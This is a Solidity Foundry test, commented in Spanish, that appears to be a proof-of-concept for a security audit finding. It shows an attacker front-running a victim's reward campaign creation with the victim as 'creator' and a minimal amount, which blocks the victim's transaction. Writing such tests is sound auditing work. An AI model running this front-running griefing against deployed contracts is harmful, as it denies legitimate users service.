// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;
import { Fixture } from "../Fixture.t.sol";
import { CampaignParameters } from "../../contracts/struct/CampaignParameters.sol";
import { Errors } from "../../contracts/utils/Errors.sol";

/// Hallazgo candidato: cualquiera puede crear una campaña poniendo a OTRO como `creator`.
/// Como el campaignId no incluye `amount`, el atacante adelanta la campaña de la víctima con un
/// monto mínimo y la transacción de la víctima revierte con CampaignAlreadyExists.
contract FrontRunCampaign is Fixture {
    function test_frontrun_bloquea_campana() public {
        vm.startPrank(guardian);
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(angle); amounts[0] = 1e8;
        creator.setRewardTokenMinAmounts(tokens, amounts);
        creator.toggleSigningWhitelist(alice);
        creator.toggleSigningWhitelist(charlie);
        vm.stopPrank();
        angle.mint(alice, 1e24); angle.mint(charlie, 1e24);
        vm.prank(alice); angle.approve(address(creator), type(uint256).max);
        vm.prank(charlie); angle.approve(address(creator), type(uint256).max);

        CampaignParameters memory victim = CampaignParameters({
            campaignId: bytes32(0), creator: address(0), rewardToken: address(angle), amount: 100_000e18,
            campaignType: 1, startTimestamp: uint32(block.timestamp + 100), duration: 7 days, campaignData: hex"1234"
        });
        // El atacante (charlie) copia los parámetros, pone creator = alice y un monto mínimo
        CampaignParameters memory griefer = victim;
        griefer.creator = alice;
        griefer.amount = 1e8 * 168; // mínimo por hora x 168 horas
        vm.prank(charlie);
        creator.createCampaign(griefer);

        vm.prank(alice);
        vm.expectRevert(Errors.CampaignAlreadyExists.selector);
        creator.createCampaign(victim);
    }
}
